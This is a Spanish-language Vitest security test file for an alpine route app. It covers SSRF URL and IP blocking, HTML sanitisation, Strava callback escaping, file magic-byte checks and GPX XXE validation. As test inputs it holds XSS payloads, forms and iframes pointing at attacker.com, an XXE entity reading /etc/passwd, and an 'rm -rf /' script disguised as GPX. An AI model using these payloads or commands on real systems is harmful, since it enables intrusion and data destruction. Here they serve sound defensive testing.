import { describe, it, expect, vi } from 'vitest';
import {
  validateExternalWebUrl,
  isIpAddressDisallowed,
  sanitizeWebHtml,
  safeFetchExternalWebContent
} from '../src/server/webExtractionSecurity';
import {
  renderSecureStravaCallbackHtml,
  escapeHtml
} from '../src/server/stravaAuthService';
import {
  detectMimeFromMagicBytes,
  validateBufferFile,
  validateGpxPointsArray,
  validateGpxXmlContent
} from '../src/server/fileValidationService';
import {
  assertNoBase64InDocument
} from '../src/utils/fileValidation';

describe('Web Extraction & SSRF Security', () => {
  describe('Protocol & URL format', () => {
    it('rechaza protocolos no HTTPS (HTTP, FTP, file, javascript)', async () => {
      const httpResult = await validateExternalWebUrl('http://www.camptocamp.org/routes/123');
      expect(httpResult.valid).toBe(false);
      expect(httpResult.reason).toMatch(/HTTPS/i);

      const ftpResult = await validateExternalWebUrl('ftp://www.camptocamp.org/file.txt');
      expect(ftpResult.valid).toBe(false);

      const jsResult = await validateExternalWebUrl('javascript:alert(1)');
      expect(jsResult.valid).toBe(false);

      const fileResult = await validateExternalWebUrl('file:///etc/passwd');
      expect(fileResult.valid).toBe(false);
    });

    it('rechaza URLs sintácticamente inválidas', async () => {
      const invalidResult = await validateExternalWebUrl('not a url');
      expect(invalidResult.valid).toBe(false);
    });
  });

  describe('Domain Allowlist', () => {
    it('permite dominios alpinos autorizados (camptocamp.org, wikiloc.com, etc.)', async () => {
      const c2cResult = await validateExternalWebUrl('https://www.camptocamp.org/routes/123');
      expect(c2cResult.valid).toBe(true);
      expect(c2cResult.hostname).toBe('www.camptocamp.org');

      const wikilocResult = await validateExternalWebUrl('https://es.wikiloc.com/rutas-alpinismo/test');
      expect(wikilocResult.valid).toBe(true);
      expect(wikilocResult.hostname).toBe('es.wikiloc.com');
    });

    it('rechaza dominios arbitrarios fuera de la lista blanca', async () => {
      const arbitraryResult = await validateExternalWebUrl('https://attacker.com/malicious-route');
      expect(arbitraryResult.valid).toBe(false);
      expect(arbitraryResult.reason).toMatch(/fuentes alpinas autorizadas/i);

      const googleResult = await validateExternalWebUrl('https://evil-google.com');
      expect(googleResult.valid).toBe(false);
    });
  });

  describe('IP Validation & SSRF Protection', () => {
    it('detecta y bloquea direcciones IP privadas, loopback, link-local y metadata', () => {
      // Loopback
      expect(isIpAddressDisallowed('127.0.0.1')).toBe(true);
      expect(isIpAddressDisallowed('127.0.1.1')).toBe(true);
      expect(isIpAddressDisallowed('::1')).toBe(true);
      expect(isIpAddressDisallowed('0.0.0.0')).toBe(true);

      // Private RFC1918
      expect(isIpAddressDisallowed('10.0.0.1')).toBe(true);
      expect(isIpAddressDisallowed('172.16.0.1')).toBe(true);
      expect(isIpAddressDisallowed('172.31.255.255')).toBe(true);
      expect(isIpAddressDisallowed('192.168.1.1')).toBe(true);

      // Link-local / Cloud Metadata (AWS, GCP, Azure)
      expect(isIpAddressDisallowed('169.254.169.254')).toBe(true);

      // IPv6 local / ULA
      expect(isIpAddressDisallowed('fe80::1')).toBe(true);
      expect(isIpAddressDisallowed('fc00::1')).toBe(true);
      expect(isIpAddressDisallowed('fd12:3456:789a::1')).toBe(true);

      // IPv4 mapped IPv6
      expect(isIpAddressDisallowed('::ffff:127.0.0.1')).toBe(true);
      expect(isIpAddressDisallowed('::ffff:169.254.169.254')).toBe(true);

      // Public IP permitida
      expect(isIpAddressDisallowed('93.184.216.34')).toBe(false);
      expect(isIpAddressDisallowed('2606:2800:220:1:248:1893:25c8:1946')).toBe(false);
    });
  });

  describe('HTML Sanitization (Static parsing sin JS ni active content)', () => {
    it('elimina scripts, formularios, iframes, objetos y handlers onclick', () => {
      const maliciousHtml = `
        <html>
          <head>
            <title>Vía Normal Naranjo de Bulnes</title>
            <script>alert("XSS")</script>
            <style>body { display: none; }</style>
          </head>
          <body>
            <h1>Vía Normal al Urriellu</h1>
            <p onclick="stealCookies()">Dificultad: V, 500m</p>
            <iframe src="https://attacker.com/cookie-stealer"></iframe>
            <form action="https://attacker.com/login" method="POST">
              <input type="password" name="pwd" value="secret" />
              <button type="submit">Enviar</button>
            </form>
            <a href="javascript:alert(1)">Enlace sospechoso</a>
            <a href="https://www.camptocamp.org/routes/safe">Enlace seguro</a>
          </body>
        </html>
      `;

      const sanitized = sanitizeWebHtml(maliciousHtml);

      // Verifica que no hay scripts ni código ejecutable
      expect(sanitized.text).toContain('Vía Normal al Urriellu');
      expect(sanitized.text).toContain('Dificultad: V, 500m');
      expect(sanitized.text).not.toContain('alert("XSS")');
      expect(sanitized.text).not.toContain('cookie-stealer');

      // Verifica HTML limpio
      expect(sanitized.cleanHtml).not.toContain('<script');
      expect(sanitized.cleanHtml).not.toContain('<form');
      expect(sanitized.cleanHtml).not.toContain('<iframe');
      expect(sanitized.cleanHtml).not.toContain('onclick');
      expect(sanitized.cleanHtml).not.toContain('javascript:');
      expect(sanitized.cleanHtml).toContain('https://www.camptocamp.org/routes/safe');
    });
  });
});

describe('Strava Callback Security', () => {
  it('escapa entidades HTML para prevenir inyección en parámetros', () => {
    expect(escapeHtml('<script>alert("xss")</script>')).toBe('&lt;script&gt;alert(&quot;xss&quot;)&lt;/script&gt;');
    expect(escapeHtml("hello ' & ' world")).toBe('hello &#039; &amp; &#039; world');
  });

  it('genera página estática con CSP estricta (sin unsafe-inline y con nonce)', () => {
    const response = renderSecureStravaCallbackHtml({
      code: 'auth_code_xyz123',
      state: 'valid_state_456'
    });

    expect(response.headers['Content-Type']).toBe('text/html; charset=utf-8');
    const csp = response.headers['Content-Security-Policy'];
    expect(csp).toBeDefined();
    // Requisito estricto: CSP sin unsafe-inline
    expect(csp).not.toContain('unsafe-inline');
    // Requiere nonce criptográfico
    expect(csp).toContain('nonce-');
    expect(csp).toContain("default-src 'none'");

    // El HTML debe contener el nonce correspondiente
    expect(response.html).toContain(`nonce="${response.nonce}"`);
  });

  it('emite postMessage exclusivamente al origen de producción y nunca con wildcard *', () => {
    const targetOrigin = 'https://alpinetracker.app';
    const response = renderSecureStravaCallbackHtml({
      code: 'valid_code',
      targetOrigin
    });

    // Requisito: postMessage únicamente al origen de producción
    expect(response.html).toContain(targetOrigin);
    expect(response.html).not.toContain("postMessage(msg, '*')");
    expect(response.html).not.toContain('postMessage(msg, "*")');
  });

  it('escapa los valores insertados en el script y en el DOM', () => {
    const maliciousCode = '"><script>alert(1)</script>';
    const response = renderSecureStravaCallbackHtml({
      code: maliciousCode,
      error: '"><img src=x onerror=alert(1)>'
    });

    expect(response.html).not.toContain('><script>alert(1)</script>');
    expect(response.html).not.toContain('<img src=x onerror=alert(1)>');
  });
});

describe('File, MIME, Size and GPX Security', () => {
  describe('MIME & Magic Bytes Detection', () => {
    it('detecta correctamente imágenes PNG por cabecera mágica (89 50 4E 47)', () => {
      const pngBuffer = Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00]);
      expect(detectMimeFromMagicBytes(pngBuffer)).toBe('image/png');
    });

    it('detecta correctamente imágenes JPEG por cabecera mágica (FF D8 FF)', () => {
      const jpegBuffer = Buffer.from([0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, 0x4A, 0x46, 0x49, 0x46]);
      expect(detectMimeFromMagicBytes(jpegBuffer)).toBe('image/jpeg');
    });

    it('detecta correctamente archivos GPX / XML por contenido textual', () => {
      const gpxBuffer = Buffer.from('<?xml version="1.0" encoding="UTF-8"?><gpx version="1.1"></gpx>', 'utf8');
      expect(detectMimeFromMagicBytes(gpxBuffer)).toBe('application/gpx+xml');
    });

    it('rechaza archivos ejecutables o scripts camuflados con extensión .png o .gpx', () => {
      // Windows executable PE header (MZ = 4D 5A)
      const fakePngExe = Buffer.from([0x4D, 0x5A, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00]);
      const result = validateBufferFile(fakePngExe, 'malicious.png', 'image');
      expect(result.valid).toBe(false);
      expect(result.error).toMatch(/no coincide con una imagen válida/i);

      // Bash script camuflado como GPX
      const fakeGpxScript = Buffer.from('#!/bin/bash\nrm -rf /', 'utf8');
      const gpxResult = validateBufferFile(fakeGpxScript, 'track.gpx', 'gpx');
      expect(gpxResult.valid).toBe(false);
      expect(gpxResult.error).toMatch(/no corresponde a un formato GPX válido/i);
    });

    it('rechaza archivos que exceden los límites máximos de tamaño', () => {
      // GPX límite 5MB
      const hugeGpxBuffer = Buffer.alloc(6 * 1024 * 1024, 'a');
      const gpxSizeResult = validateBufferFile(hugeGpxBuffer, 'huge.gpx', 'gpx');
      expect(gpxSizeResult.valid).toBe(false);
      expect(gpxSizeResult.error).toMatch(/supera el tamaño máximo/i);

      // Imagen límite 10MB
      const hugeImgBuffer = Buffer.alloc(11 * 1024 * 1024);
      hugeImgBuffer[0] = 0x89; hugeImgBuffer[1] = 0x50; hugeImgBuffer[2] = 0x4E; hugeImgBuffer[3] = 0x47;
      const imgSizeResult = validateBufferFile(hugeImgBuffer, 'huge.png', 'image');
      expect(imgSizeResult.valid).toBe(false);
      expect(imgSizeResult.error).toMatch(/supera el tamaño máximo/i);
    });
  });

  describe('GPX Point, Coordinate & XXE Validation', () => {
    it('rechaza ataques de XML External Entity (XXE) en GPX', () => {
      const xxeGpx = `<?xml version="1.0"?>
        <!DOCTYPE gpx [
          <!ENTITY xxe SYSTEM "file:///etc/passwd">
        ]>
        <gpx version="1.1"><trk><trkseg><trkpt lat="42.5" lon="1.5"><ele>2000</ele></trkpt></trkseg></trk></gpx>`;

      const result = validateGpxXmlContent(xxeGpx);
      expect(result.valid).toBe(false);
      expect(result.error).toMatch(/entidades externas/i);
    });

    it('rechaza archivos GPX con más de 50,000 puntos', () => {
      // Simula array con 50,001 puntos
      const points = Array.from({ length: 50001 }, () => ({
        lat: 42.0,
        lng: 1.0,
        ele: 1500
      }));

      const result = validateGpxPointsArray(points);
      expect(result.valid).toBe(false);
      expect(result.error).toMatch(/50000|50,000/i);
    });

    it('rechaza puntos con NaN, Infinity o coordenadas fuera de rango geográfico', () => {
      // Coordenada lat fuera de [-90, 90]
      const invalidLatResult = validateGpxPointsArray([{ lat: 95.0, lng: 1.5 }]);
      expect(invalidLatResult.valid).toBe(false);
      expect(invalidLatResult.error).toMatch(/latitud imposible|latitud inválida/i);

      // Coordenada lng fuera de [-180, 180]
      const invalidLngResult = validateGpxPointsArray([{ lat: 42.0, lng: 185.0 }]);
      expect(invalidLngResult.valid).toBe(false);
      expect(invalidLngResult.error).toMatch(/longitud imposible|longitud inválida/i);

      // NaN
      const nanResult = validateGpxPointsArray([{ lat: NaN, lng: 1.5 }]);
      expect(nanResult.valid).toBe(false);
      expect(nanResult.error).toMatch(/latitud inválida/i);

      // Infinity
      const infResult = validateGpxPointsArray([{ lat: 42.0, lng: Infinity }]);
      expect(infResult.valid).toBe(false);
      expect(infResult.error).toMatch(/longitud inválida/i);
    });

    it('rechaza timestamps inválidos en puntos GPX', () => {
      const invalidTimeResult = validateGpxPointsArray([{
        lat: 42.0,
        lng: 1.5,
        time: 'not-a-valid-date-string'
      }]);
      expect(invalidTimeResult.valid).toBe(false);
      expect(invalidTimeResult.error).toMatch(/timestamp.*inválido/i);
    });

    it('acepta puntos GPX válidos y bien formados', () => {
      const validPoints = [
        { lat: 42.505, lng: 1.521, ele: 2350, time: '2026-08-15T09:30:00.000Z' },
        { lat: 42.506, lng: 1.522, ele: 2365, time: '2026-08-15T09:30:10.000Z' }
      ];
      const result = validateGpxPointsArray(validPoints);
      expect(result.valid).toBe(true);
      expect(result.pointCount).toBe(2);
    });
  });

  describe('Base64 Prevention in Firestore Documents', () => {
    it('bloquea documentos que intentan almacenar base64 en campos de imagen', () => {
      const docWithBase64Image = {
        name: 'Escalada en Riglos',
        imageUrl: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==',
        status: 'Completed'
      };

      expect(() => assertNoBase64InDocument(docWithBase64Image)).toThrowError(
        /No se permite almacenar datos en formato base64/i
      );
    });

    it('bloquea documentos con base64 anidado en objetos o arrays', () => {
      const docWithNestedBase64 = {
        name: 'Vía del Pájaro',
        photos: [
          'https://res.cloudinary.com/demo/image/upload/sample.jpg',
          'data:image/jpeg;base64,/9j/4AAQSkZJRgABAQEASABIAAD/2wBD...'
        ]
      };

      expect(() => assertNoBase64InDocument(docWithNestedBase64)).toThrowError(
        /No se permite almacenar datos en formato base64/i
      );
    });

    it('permite documentos con URLs limpias de Cloudinary o marcadores de cola offline', () => {
      const cleanDoc = {
        userId: 'user_123',
        name: 'Aneto Cresta de Llosás',
        imageUrl: 'https://res.cloudinary.com/alpine/image/upload/v1234/aneto.jpg',
        croquisUrl: 'offline-pending-croquis:act-999',
        status: 'Completed'
      };

      expect(() => assertNoBase64InDocument(cleanDoc)).not.toThrow();
    });
  });
});
